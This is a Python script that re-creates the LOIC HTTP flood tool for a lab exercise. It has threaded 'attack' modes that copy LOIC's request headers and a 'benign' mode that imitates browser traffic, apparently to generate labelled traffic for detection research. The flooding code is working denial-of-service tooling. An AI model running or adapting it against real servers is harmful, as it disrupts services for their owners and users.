#!/usr/bin/env python3
"""LOIC HTTP flood re-implementation for a cyberlab mission (issue #91, T1498.001).

Follows NewEraCracker/LOIC src/HTTPFlooder.cs bw_DoWork and src/Functions.cs
RandomHttpHeader / RandomUserAgent (v2.9.9.9), and the older generation of
HTTPFlooder.cs (commit e1bca74cae, MSIE 6.0 User-Agent, no Accept header):
each worker thread loops: new TCP socket (NoDelay), connect, send one request,
read up to 128 bytes when "wait for reply" is set, close, sleep Delay+1 ms.
LOIC defaults: 10 threads, subsite "/", port 80, wait for reply on.

Modes: attack (2016 header generation), attack-v2010 (older generation),
benign (browser-like page loads and a few API calls at human pace).
Stdlib only; targets the lab victim only.
"""
import random, socket, sys, threading, time

HOST, MODE = sys.argv[1], sys.argv[2]
time.sleep(2)
IP = socket.gethostbyname(HOST)
PORT, THREADS, PER_THREAD, DELAY_MS = 80, 10, 30, 0
NTV = ["6.0", "6.1", "6.2", "6.3", "10.0"]
rnd = random.Random(91)
lock = threading.Lock()

def random_user_agent():
    with lock:
        v = rnd.randrange(36, 47); nt = rnd.choice(NTV)
        if rnd.random() >= 0.5:
            return "Mozilla/5.0 (Windows NT %s; WOW64; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (nt, v, v)
        return "Mozilla/5.0 (Windows NT %s; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (nt, v, v)

def header_2016(subsite="/"):
    # Functions.RandomHttpHeader("GET", subsite, host, random=False, gzip=False, keep_alive=0)
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n\r\n" % (subsite, IP, random_user_agent())).encode()

def header_2010(subsite="/"):
    # HTTPFlooder.cs @e1bca74cae: "GET {0} HTTP/1.1{2}Host: {3}{2}User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0){2}{4}{2}"
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0)\r\n\r\n" % (subsite, IP)).encode()

def flooder(make):
    sent = 0
    while sent < PER_THREAD:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(5)
        try:
            s.connect((IP, PORT))
            s.send(make())
            s.recv(128)            # Resp = true: one Receive of up to 128 bytes
            sent += 1
        except OSError:
            pass
        finally:
            s.close()
        time.sleep((DELAY_MS + 1) / 1000.0)

def flood(make):
    ts = [threading.Thread(target=flooder, args=(make,)) for _ in range(THREADS)]
    for t in ts: t.start()
    for t in ts: t.join()

FIREFOX = ("Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0")
def browser_request(path, accept):
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: %s\r\n"
            "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n"
            "Connection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\n\r\n" % (path, HOST, FIREFOX, accept)).encode()

def read_reply(s):
    data = b""
    while b"\r\n\r\n" not in data:
        chunk = s.recv(4096)
        if not chunk: return data
        data += chunk
    head, _, body = data.partition(b"\r\n\r\n")
    clen = 0
    for line in head.split(b"\r\n"):
        if line.lower().startswith(b"content-length:"): clen = int(line.split(b":")[1])
    while len(body) < clen:
        chunk = s.recv(4096)
        if not chunk: break
        body += chunk
    return head

def benign():
    objs = [("/", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
            ("/style.css", "text/css,*/*;q=0.1"), ("/app.js", "*/*"),
            ("/logo.png", "image/avif,image/webp,*/*"), ("/favicon.ico", "image/avif,image/webp,*/*"),
            ("/news.html", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")]
    for page in range(3):
        conns = [socket.create_connection((IP, PORT)) for _ in range(2)]
        for i, (path, acc) in enumerate(objs):
            c = conns[i % 2]; c.sendall(browser_request(path, acc)); read_reply(c)
            time.sleep(0.15)
        for c in conns: c.close()
        time.sleep(1.5)
    for i in range(5):
        c = socket.create_connection((IP, PORT))
        c.sendall(("GET /status?i=%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.5.0\r\nAccept: */*\r\n\r\n" % (i, HOST)).encode()); read_reply(c); c.close()
        time.sleep(0.4)
        c = socket.create_connection((IP, PORT))
        c.sendall(("GET /api/items/%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: python-requests/2.32.3\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n" % (i, HOST)).encode()); read_reply(c); c.close()
        time.sleep(0.4)

if MODE == "attack": flood(header_2016)
elif MODE == "attack-v2010": flood(header_2010)
elif MODE == "benign": benign()
else: sys.exit("unknown mode " + MODE)
print("done", MODE)
